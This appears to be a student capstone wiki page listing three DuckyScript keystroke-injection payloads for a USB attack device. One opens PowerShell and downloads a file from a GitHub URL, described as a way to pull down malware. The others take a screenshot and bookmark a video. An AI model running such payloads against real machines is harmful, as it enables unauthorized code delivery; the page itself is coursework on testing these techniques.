# Results so far



# Attack code examples

<details>

<summary>Opening powerhshell and getting a web request</summary>

Created 12/3/25

**Summary**: Works by opening powershell and then getting a web request. Doesn't fully work due to needing permissions for the request, could be used to pull down malware or other services from our wiki.

```
REM Example Modifier Key Combo Keystroke Injection for Windows
ATTACKMODE HID STORAGE
DELAY 250
WINDOWS-r
DELAY 500
STRING powershell.exe
DELAY 500
ENTER
DELAY 500
STRING 
DELAY 1000
STRING Invoke-WebRequest -Uri https://github.com/GavinFrancisco/Capstone-Wiki---CCC-410/blob/main/testing -Outfile = C:\Users\
DELAY 500
ENTER
```

</details>

<details>

<summary>Taking a screenshot</summary>

Created 1/28/26

**Summary**: This works by opening notepad, saying enjoy this screenshot before taking a snapshot of the current desktop. Then closes notepad.

```
DELAY 3000
WINDOWS r
DELAY 1000
STRING notepad
ENTER
DELAY 1000
STRING enjoy this screenshot!
DELAY 1000
WINDOWS PRINTSCREEN
DELAY 3000
ENTER
DELAY 1000
ALT F4
```

</details>

<details>

<summary>Bookmarking a tab</summary>

Created 2/11/26

**Summary**: This script works by opening firefox and entering the URL to a youtube video. Then creates a bookmark of the youtube video called bookmark

```
DELAY 3000
WINDOWS r
DELAY 1000
STRING firefox
DELAY 500
ENTER
DELAY 500
STRING https://www.youtube.com/watch?v=Aq5WXmQQooo&list=RDAq5WXmQQooo&start_radio=1
ENTER
DELAY 500
CTRL d
DELAY 500
STRING homework
DELAY 500
ENTER
```
</details>
